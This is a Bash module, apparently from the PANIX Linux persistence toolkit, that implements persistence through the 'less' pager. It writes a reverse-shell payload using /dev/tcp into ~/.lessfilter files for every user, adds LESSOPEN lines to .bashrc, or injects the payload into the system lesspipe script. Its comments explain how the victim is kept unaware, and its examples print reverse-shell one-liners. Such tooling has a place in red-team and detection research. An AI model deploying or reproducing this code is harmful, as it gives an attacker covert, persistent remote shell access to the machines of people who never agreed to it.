setup_less() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local mechanism=""
	local command=""
	local path=""

	if ! command -v less &>/dev/null; then
		echo "Error: 'less' is not installed. Please install less to use this mechanism."
		exit 1
	fi

	usage_less() {
		echo "Usage: ./panix.sh --less [OPTIONS]"
		echo "--examples                              Display command examples"
		echo "--default                               Use default less persistence settings"
		echo "  --ip <ip>                               Specify IP address"
		echo "  --port <port>                           Specify port number"
		echo "  --lessfilter                            Establish persistence through ~/.lessfilter"
		echo "  --lesspipe                              Establish persistence through /usr/bin/lesspipe.sh"
		echo "--custom                                Use custom less persistence settings"
		echo "  --command <command>                     Specify custom persistence command"
		echo "  --path <path>                           Specify custom file path"
		echo "--help|-h                               Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--lessfilter | --lesspipe )
				mechanism=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --less --default --ip 10.10.10.10 --port 1337 --lessfilter"
				echo "sudo ./panix.sh --less --default --ip 10.10.10.10 --port 1337 --lesspipe"
				echo ""
				echo "--custom:"
				echo "./panix.sh --less --custom --command '#!/bin/bash\nnohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --path \"\$HOME/.lessfilter\""
				echo "sudo ./panix.sh --less --custom --command 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --path /usr/bin/lesspipe.sh"
				exit 0
				;;
			--help|-h )
				usage_less
				exit 0
				;;
			* )
				echo "Invalid option for --less: $1"
				echo "Try './panix.sh --less --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --less --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --lessfilter or --lesspipe."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi

		local payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"

		case $mechanism in
		# Reference: https://osdfir.blogspot.com/2025/09/less-is-more.html
			--lessfilter )
				# ~/.lessfilter is a user-controlled preprocessing script.
				# We also set LESSOPEN in .bashrc so that less invokes it.
				# The || prefix tells less to display the file normally when
				# the filter returns a non-zero exit code.

				# Helper: deploy .lessfilter and configure LESSOPEN for a single user
				deploy_lessfilter() {
					local home_dir="$1"
					local filter_file="${home_dir}/.lessfilter"
					local bashrc="${home_dir}/.bashrc"

					# Backup existing .lessfilter if present
					if [[ -f "$filter_file" ]]; then
						cp "$filter_file" "${filter_file}.bak"
						echo "[*] Existing .lessfilter backed up to ${filter_file}.bak"
					fi

					# Write the filter script. exit 1 makes less fall back to
					# normal display so the user does not notice anything.
					printf '#!/bin/bash\n# PANIX\n%s\nexit 1\n' "$payload" > "$filter_file"
					chmod +x "$filter_file"
					echo "[+] Malicious .lessfilter created at: $filter_file"

					# Ensure LESSOPEN is set in .bashrc so less actually calls the filter.
					# On Ubuntu the default LESSOPEN uses /usr/bin/lesspipe which does NOT
					# invoke ~/.lessfilter, so we must configure it explicitly.
					if [[ -f "$bashrc" ]]; then
						# Remove any existing PANIX LESSOPEN line to avoid duplicates
						sed -i '/LESSOPEN.*# PANIX/d' "$bashrc"
					fi
					printf 'export LESSOPEN="||%s %%s" # PANIX\n' "$filter_file" >> "$bashrc"
					echo "[+] LESSOPEN configured in: $bashrc"

					# Fix ownership when running as root for non-root users
					if check_root; then
						local owner
						owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
						if [[ -n "$owner" ]]; then
							chown "$owner" "$filter_file"
						fi
					fi
				}

				if check_root; then
					# As root, deploy for root and all non-system users
					deploy_lessfilter "/root"
					for user_home in /home/*; do
						if [[ -d "$user_home" ]]; then
							deploy_lessfilter "$user_home"
						fi
					done
				else
					deploy_lessfilter "$HOME"
				fi
				;;
			--lesspipe )
				# Inject into /usr/bin/lesspipe.sh - root only
				if ! check_root; then
					echo "Error: --lesspipe requires root privileges."
					echo "The file /usr/bin/lesspipe.sh is owned by root."
					exit 1
				fi

				# Find the lesspipe script (different distros use different paths/names)
				local lesspipe_path=""
				for candidate in /usr/bin/lesspipe.sh /usr/bin/lesspipe /usr/local/bin/lesspipe.sh; do
					if [[ -f "$candidate" ]]; then
						lesspipe_path="$candidate"
						break
					fi
				done

				if [[ -z $lesspipe_path ]]; then
					echo "Error: Could not find lesspipe.sh on this system."
					echo "Checked: /usr/bin/lesspipe.sh, /usr/bin/lesspipe, /usr/local/bin/lesspipe.sh"
					exit 1
				fi

				# Backup the original file
				cp "$lesspipe_path" "${lesspipe_path}.bak"
				echo "[*] Original lesspipe backed up to ${lesspipe_path}.bak"

				# Inject the payload after the shebang line
				sed -i "1 a\\# PANIX\n${payload}" "$lesspipe_path"

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious payload injected into: $lesspipe_path"
				else
					echo "Error: Failed to inject payload into $lesspipe_path."
					# Restore backup on failure
					mv "${lesspipe_path}.bak" "$lesspipe_path"
					exit 1
				fi
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi

		# Backup existing file if present
		if [[ -f "$path" ]]; then
			cp "$path" "${path}.bak"
			echo "[*] Existing file backed up to ${path}.bak"
		fi

		# Write the custom command to the file
		echo -e "$command" > "$path"
		chmod +x "$path"

		if [[ $? -eq 0 ]]; then
			echo "[+] Custom less persistence file created at: $path"
		else
			echo "Error: Failed to create file at $path."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --less."
		echo "Try './panix.sh --less --help' for more information."
		exit 1
	fi

	echo "[+] Less persistence established!"
	echo "[*] Persistence triggers when the user runs 'less <any_file>'."
}
